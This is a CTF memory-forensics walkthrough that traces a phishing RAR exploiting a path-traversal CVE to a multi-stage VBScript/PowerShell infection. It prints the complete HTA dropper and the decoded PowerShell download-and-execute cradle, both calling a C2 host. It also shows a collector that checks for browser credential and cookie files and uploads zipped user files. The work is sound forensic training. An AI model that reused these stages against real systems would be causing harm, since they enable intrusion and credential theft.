---
title: "niteCTF 2026: nitecorp"
description: "A walkthrough of memory forensic challenge investigating a phishing mail that exploits CVE-2025-8088 to deploy multi-stage VBScript payloads."
publishDate: "2026-12-15"
tags: ["ctf", "dfir", "memory", "malware"]
section: "posts"
draft: False
coverImage:
  src: "/images/niteCTF/logo.png"
  alt: "thumbnail"
---

# nitecorp
**Description**: <br>A counter-intelligence analyst's workstation was isolated after an unexpected upload to a lab staging server; the analyst claims to have noticed nothing except an ordinary-looking security-update email..<br>
**Author: hollo**

### Q1: What was the email address of the target victim? (Format: john.doe@example.com)
> vnutri94@gmail.com

Check `pslist`'s result, I found lots of `Thunderbird` process.
```
7012    8736    thunderbird.ex  0x8c084ea05080  21      -       4       False   2026-12-07 18:06:29.000000 UTC  N/A     Disabled
8484    8736    thunderbird.ex  0x8c084f31e080  4       -       4       False   2026-12-07 18:06:29.000000 UTC  N/A     Disabled
9172    8736    thunderbird.ex  0x8c0851195080  23      -       4       False   2026-12-07 18:06:33.000000 UTC  N/A     Disabled
```
Then I check `Inbox` mail from `\Users\Vnutri\AppData\Roaming\Thunderbird\Profiles\u12v23re.default-release\Mail\pop.gmail.com\Inbox`.
```shell
$ cat filescan.txt |grep -i "Thunderbird"|grep -i "mail"
0x8c08507223f0  \Users\Vnutri\AppData\Roaming\Thunderbird\Profiles\u12v23re.default-release\Mail\pop.gmail.com\Inbox
0x8c0851926400  \Users\Vnutri\AppData\Roaming\Thunderbird\Profiles\u12v23re.default-release\Mail\Local Folders\Unsent Messages.msf
0x8c0851928660  \Users\Vnutri\AppData\Roaming\Thunderbird\Profiles\u12v23re.default-release\Mail\pop.gmail.com\Inbox.msf

$ vol3 -f Nitecorp.raw windows.dumpfiles --virtaddr 0x8c08507223f0
```
Victim with email adddress `vnutri94@gmail.com` got phishing email from Nitecorp `nitecorp3@gmail.com`. Nitecorp asked victim to update endpoint and attached `Security_Update.rar`.
```
From: Nitecorp <nitecorp3@gmail.com>
Date: Sat, 5 Dec 2026 17:23:26 +0530
...
Subject: Urgent Security Update
To: "vnutri94@gmail.com" <vnutri94@gmail.com>
...
IT Security has published a critical endpoint update. The attached bulletin
explains the exposure; the update will apply automatically at your next
sign-in. Please review it before the end of the day.
...
Content-Type: application/x-compressed; name="Security_Update.rar"
Content-Disposition: attachment; filename="Security_Update.rar"
Content-Transfer-Encoding: base64
Content-ID: <f_mxact4oj0>
X-Attachment-Id: f_mxact4oj0
```
### Q2: What was the CVE used to infiltrate the system? (Format: CVE-0000-0000)
> CVE-2025-8088

Archive extension `rar` brings `CVE-2025-8088` to my mind :)
CVE relate to a path traversal vulnerability. <br>
At offset `0x00000627` of `Security_Update.rar`, there are indicators of path traversal leading to the Startup folder.
`..\..\..\..\..\..\..\..\Users\Vnutri\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\NetworkDiagnosticsHandler.hta`<br>
When user login, `NetworkDiagnosticsHandler.hta` will be loaded and ran by `mshta.exe`.
```shell
00000610: b9fa 9801 0323 8401 e20b 04e2 0b00 986e  .....#.........n
00000620: bc9c 0000 0353 544d 8201 073a 2e2e 5c2e  .....STM...:..\.
00000630: 2e5c 2e2e 5c2e 2e5c 2e2e 5c2e 2e5c 2e2e  .\..\..\..\..\..
00000640: 5c2e 2e5c 5573 6572 735c 566e 7574 7269  \..\Users\Vnutri
00000650: 5c41 7070 4461 7461 5c52 6f61 6d69 6e67  \AppData\Roaming
00000660: 5c4d 6963 726f 736f 6674 5c57 696e 646f  \Microsoft\Windo
00000670: 7773 5c53 7461 7274 204d 656e 755c 5072  ws\Start Menu\Pr
00000680: 6f67 7261 6d73 5c53 7461 7274 7570 5c4e  ograms\Startup\N
00000690: 6574 776f 726b 4469 6167 6e6f 7374 6963  etworkDiagnostic
000006a0: 7348 616e 646c 6572 2e68 7461 3c21 444f  sHandler.hta<!DO
```
### Q3: What is the IP for the attacker's initial C2 server? (Format: 10.0.0.0)
> 10.0.3.2

VBS script download `http://10.0.3.2:8080/functions/v1/security-update/02.12.2026/update/capture.pdf` and put it into `%TEMP%` as `~DF4B00.dat` then executed by `mshta.exe`
```xml
$ cat NetworkDiagnosticsHandler.hta

<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<title>Security Update Assistant</title>
<HTA:APPLICATION
  ID="oHTA"
  APPLICATIONNAME="Security Update Assistant"
  BORDER="none"
  CAPTION="no"
  SHOWINTASKBAR="no"
  SINGLEINSTANCE="yes"
  SYSMENU="no"
  WINDOWSTATE="minimize"
/>
</head>
<body>
<script language="VBScript">
  Dim sh, fso, x, st, p, u, selfPath, holdSelf, holdPayload, selfData, payloadData
  Set sh  = CreateObject("WScript.Shell")
  Set fso = CreateObject("Scripting.FileSystemObject")
  Randomize
  p = sh.ExpandEnvironmentStrings("%TEMP%") & "\~DF" & Hex(Int(Rnd() * 65535)) & ".dat"
  u = "http://10.0.3.2:8080/functions/v1/security-update/" & _
      "02.12.2026/update/capture.pdf"

  On Error Resume Next
  selfPath = sh.ExpandEnvironmentStrings("%APPDATA%") & _
             "\Microsoft\Windows\Start Menu\Programs\Startup\NetworkDiagnosticsHandler.hta"
  Set holdSelf = fso.OpenTextFile(selfPath, 1, False)
  If Err.Number = 0 Then selfData = holdSelf.ReadAll
  Err.Clear
  Set x = CreateObject("MSXML2.ServerXMLHTTP.6.0")
  x.setTimeouts 5000, 5000, 8000, 8000
  x.Open "GET", u, False
  x.Send

  If Err.Number = 0 And x.Status = 200 Then
    Set st = fso.CreateTextFile(p, True)
    st.Write x.responseText
    st.Close
    Set holdPayload = fso.OpenTextFile(p, 1, False)
    If Err.Number = 0 Then payloadData = holdPayload.ReadAll
    Err.Clear
    sh.Run "mshta.exe " & Chr(34) & p & Chr(34), 0, False
  End If
  Err.Clear
  On Error GoTo 0
</script>
</body>
</html>
```
Proof of execution from pslist and cmdline results.
```shell
$ cat pslist.txt |grep mshta
372     7964    mshta.exe       0x8c084fa93080  16      -       4       True    2026-12-07 18:06:01.000000 UTC  N/A     Disabled
4796    372     mshta.exe       0x8c084f8d5080  16      -       4       True    2026-12-07 18:06:06.000000 UTC  N/A     Disabled

$ cat cmdline.txt |grep mshta
372     mshta.exe       "C:\Windows\SysWOW64\mshta.exe" "C:\Users\Vnutri\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\NetworkDiagnosticsHandler.hta" {1E460BD7-F1C3-4B2E-88BF-4E770A288AF5}{1E460BD7-F1C3-4B2E-88BF-4E770A288AF5}
4796    mshta.exe       "C:\Windows\System32\mshta.exe" "C:\Users\Vnutri\AppData\Local\Temp\~DF4B00.dat"
```
### Q4: What is the victim's internal IP? (Format: 10.0.0.0)
> 10.0.3.15

```shell
$ cat netstat.txt |grep "10.0.3.2"
0x8c084f785870  TCPv4   10.0.3.15       50667   10.0.3.2        8080    ESTABLISHED     372     mshta.exe       2026-12-07 18:06:05.000000 UTC
0x8c084e0efa20  TCPv4   10.0.3.15       50729   10.0.3.2        9000    ESTABLISHED     7748    powershell.exe  2026-12-07 18:06:22.000000 UTC
0x8c08501064a0  TCPv4   10.0.3.15       50730   10.0.3.2        9000    ESTABLISHED     5980    cscript.exe     2026-12-07 18:06:24.000000 UTC
0x8c084f8c1a20  TCPv4   10.0.3.15       50759   10.0.3.2        9100    ESTABLISHED     5980    cscript.exe     2026-12-07 18:06:36.000000 UTC
```

### Q5: List the files executed by the process chain from Startup to Loader. (Format: FileName1.xxx_FileName2.xxx_FileName3.xxx)
> NetworkDiagnosticsHandler.hta_~DF4B00.dat_g5606.db

Looking at pstree result, `mshta` process (PID 4796) launched powershell process. 
```shell
$ vol3 -f Nitecorp.raw windows.pstree|awk '{print $1,$2,$3,$4}'

...

*** 372 7964 mshta.exe
**** 4796 372 mshta.exe
***** 7748 4796 powershell.exe
****** 8136 7748 conhost.exe
****** 5980 7748 cscript.exe
...
```

```powershell
$ cat cmdline.txt |grep 7748
7748    powershell.exe  "C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe" -nop -w hidden -enc JABrACAAPQAgACcASgBFAFYAeQBjAG0AOQB5AFEAVwBOADAAYQBXADkAdQBVAEgASgBsAFoAbQBWAHkAWgBXADUAagBaAFMAQQA5AEkAQwBkAFQAYQBXAHgAbABiAG4AUgBzAGUAVQBOAHYAYgBuAFIAcABiAG4AVgBsAEoAdwBvAGsAZABTAEEAOQBJAEMAZwBpAGUAegBCADkATwBpADgAdgBlAHoARgA5AE8AbgBzAHkAZgBTADkANwBNADMAMABpAEkAQwAxAG0ASQBDAEoAbwBkAEgAUgB3AEkAaQB3AGkATQBUAEEAdQBNAEMANAB6AEwAagBJAGkATABDAEkANQBNAEQAQQB3AEkAaQB3AGkAWQAyAEYAagBhAEcAVQB2AE8AVwBZAHkAWQB5ADkAcwBiADIARgBrAFoAWABJAHUAWgBHAEkAaQBLAFEAbwBrAGMAQwBBADkASQBGAHQASgBUAHkANQBRAFkAWABSAG8AWABUAG8ANgBRADIAOQB0AFkAbQBsAHUAWgBTAGcAawBaAFcANQAyAE8AbABSAEYAVABWAEEAcwBJAEMAZwBpAFoAMwBzAHcATwBsAGgAOQBMAG0AUgBpAEkAaQBBAHQAWgBpAEEAbwBSADIAVgAwAEwAVgBKAGgAYgBtAFIAdgBiAFMAQQB0AFQAVwBGADQAYQBXADEAMQBiAFMAQQAyAE4AVABVAHoATgBTAGsAcABLAFEAbwBrAGQAeQBBADkASQBFADUAbABkAHkAMQBQAFkAbQBwAGwAWQAzAFEAZwBUAG0AVgAwAEwAbABkAGwAWQBrAE4AcwBhAFcAVgB1AGQAQQBvAGsAZAB5ADUARQBiADMAZAB1AGIARwA5AGgAWgBFAFoAcABiAEcAVQBvAEoASABVAHMASQBDAFIAdwBLAFEAcABKAGIAbgBaAHYAYQAyAFUAdABSAFgAaAB3AGMAbQBWAHoAYwAyAGwAdgBiAGkAQQBvAEkAbQBOAHoAWQAzAEoAcABjAEgAUQB1AFoAWABoAGwASQBDADgAdgBiAG0AOQBzAGIAMgBkAHYASQBDADgAdgBSAFQAcAAyAFkAbgBOAGoAYwBtAGwAdwBkAEMANQBsAGIAbQBOAHYAWgBHAFUAZwBZAEMASgA3AE0ASAAxAGcASQBpAEkAZwBMAFcAWQBnAEoASABBAHAAQwBnAD0APQAnAAoASQBuAHYAbwBrAGUALQBFAHgAcAByAGUAcwBzAGkAbwBuACAAKABbAFQAZQB4AHQALgBFAG4AYwBvAGQAaQBuAGcAXQA6ADoAVQBUAEYAOAAuAEcAZQB0AFMAdAByAGkAbgBnACgAWwBDAG8AbgB2AGUAcgB0AF0AOgA6AEYAcgBvAG0AQgBhAHMAZQA2ADQAUwB0AHIAaQBuAGcAKAAkAGsAKQApACkACgA=
```
Decode base64 then we got:
```powershell
$k = 'JEVycm9yQWN0aW9uUHJlZmVyZW5jZSA9ICdTaWxlbnRseUNvbnRpbnVlJwokdSA9ICgiezB9Oi8vezF9OnsyfS97M30iIC1mICJodHRwIiwiMTAuMC4zLjIiLCI5MDAwIiwiY2FjaGUvOWYyYy9sb2FkZXIuZGIiKQokcCA9IFtJTy5QYXRoXTo6Q29tYmluZSgkZW52OlRFTVAsICgiZ3swOlh9LmRiIiAtZiAoR2V0LVJhbmRvbSAtTWF4aW11bSA2NTUzNSkpKQokdyA9IE5ldy1PYmplY3QgTmV0LldlYkNsaWVudAokdy5Eb3dubG9hZEZpbGUoJHUsICRwKQpJbnZva2UtRXhwcmVzc2lvbiAoImNzY3JpcHQuZXhlIC8vbm9sb2dvIC8vRTp2YnNjcmlwdC5lbmNvZGUgYCJ7MH1gIiIgLWYgJHApCg=='
Invoke-Expression ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($k)))
```
Continue decode `$k` with base64.
```powershell
$ErrorActionPreference = 'SilentlyContinue'
$u = ("{0}://{1}:{2}/{3}" -f "http","10.0.3.2","9000","cache/9f2c/loader.db")
$p = [IO.Path]::Combine($env:TEMP, ("g{0:X}.db" -f (Get-Random -Maximum 65535)))
$w = New-Object Net.WebClient
$w.DownloadFile($u, $p)
Invoke-Expression ("cscript.exe //nologo //E:vbscript.encode `"{0}`"" -f $p)
```
This powershell command downloaded `loader.db` and saved it as `g5606.db` then executed it with `cscript.exe`
```shell
$ cat cmdline.txt |grep "cscript"
5980    cscript.exe     "C:\Windows\system32\cscript.exe" //nologo //E:vbscript.encode C:\Users\Vnutri\AppData\Local\Temp\g5606.db
```
### Q6: What is the value of the key used by the loader? (Format: XXXX-XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXXX)
> NITE-7C4E1A92-3B6D-4F08-9A5E-D2C81B7F6043

Dump process with pid 5980 (`cscript.exe`) and string grep :vvv
```shell
$ vol3 -f Nitecorp.raw windows.memmap --pid 5980 --dump

$ strings -e l pid.5980.dmp |grep -E '[A-Za-z0-9]{4}-[A-Za-z0-9]{8}-[A-Za-z0-9]{4}-[A-Za-z0-9]{4}-[A-Za-z0-9]{4}-[A-Za-z0-9]{12}'
ects\Global\MpEvent-C90330B8-4091-2F5D-8162-916FA469CB74fh
NITE-7C4E1A92-3B6D-4F08-9A5E-D2C81B7F6043
NITE-7C4E1A92-3B6D-4F08-9A5E-D2C81B7F6043
h = "NITE-7C4E1A92-3B6D-4F08-9A5E-D2C81B7F6043"
```
### Q7: What URL did the collector use, and what was the TypedPaths\url2 value? (Format: collectorurl_url2)
> http://10.0.3.2:9100/upload/8t7c1rp6_http://10.0.3.2:9001/static-cdn-9f2c

I grep `NITE-7C4E1A92-3B6D-4F08-9A5E-D2C81B7F6043` and find something relate this key around 40 line (-C40)
```shell
$ strings -e l pid.5980.dmp |grep -E -C40 "NITE-7C4E1A92-3B6D-4F08-9A5E-D2C81B7F6043"
...
--
IFile.Name();
.IFolder.SubFolders();
>IFolderCollection._NewEnum();
IFileSystem3.GetFolder("C:\Users\Vnutri\AppData\Local\Google\Chrome\User Data");
IFileSystem3.FileExists("C:\Users\Vnutri\OneDrive - NiteCorp\Cases\DirtyHands\Classified_CaseProfile.pdf");
IFileSystem3.FileExists("C:\Users\Vnutri\AppData\Local\Google\Chrome\User Data\Default\Login Data");
IFileSystem3.FileExists("C:\Users\Vnutri\AppData\Local\Google\Chrome\User Data\Default\Cookies");
IFileSystem3.CreateTextFile("C:\Users\Vnutri\AppData\Local\Temp\s_5x3uqt\manifest.txt", "true");
NITextStream.WriteLine("host=VNUTRI");
hIWshShell3.ExpandEnvironmentStrings("%USERNAME%");
NITextStream.WriteLine("user=Vnutri");
VITextStream.WriteLine("serial=A67C67F7");
vITextStream.WriteLine("collected=12/7/2026 11:36:25 PM");
FITextStream.WriteLine("files=1");
,ITextStream.Close();
`IWshShell3.ExpandEnvironmentStrings("%TEMP%");
IWshShell3.Run("powershell.exe -nop -w hidden -c "Compress-Archive -Path 'C:\Users\Vnutri\", "0", "true");
(_Stream.Type("1");
"_Stream.Open();
_Stream.LoadFromFile("C:\Users\Vnutri\AppData\Local\Temp\l_4rpikq.zip");
"_Stream.Read();
$_Stream.Close();
IServerXMLHTTPRequest2.setTimeouts("4000", "4000", "6000", "6000");
IServerXMLHTTPRequest2.open("POST", "http://10.0.3.2:9100/upload/8t7c1rp6", "false");
setTimeouts
IServerXMLHTTPRequest2
open
IServerXMLHTTPRequest2
IServerXMLHTTPRequest2
status
node
WScript.Shell
CreateObject
Scripting.FileSystemObject
%USERPROFILE%
ExpandEnvironmentStrings
\Downloads\Security_Update.rar
FileExists
WScript
Quit
NITE-7C4E1A92-3B6D-4F08-9A5E-D2C81B7F6043
http://10.0.3.2:9000/cache/9f2c/config
```
This relates to data exfiltration

```powershell
IWshShell3.Run("powershell.exe -nop -w hidden -c "Compress-Archive -Path 'C:\Users\Vnutri\", "0", "true");
...
IServerXMLHTTPRequest2.open("POST", "http://10.0.3.2:9100/upload/8t7c1rp6", "false");
```


```shell
$ strings -e l pid.5980.dmp |grep "TypedPaths"
...
IWshShell3.RegWrite("HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\TypedPaths\url2", "http://10.0.3.2:9001/static-cdn-9f2c", "REG_SZ");
...
```
All done! Flag: `nite{unv31l3d_th3_m4try0shk4}`
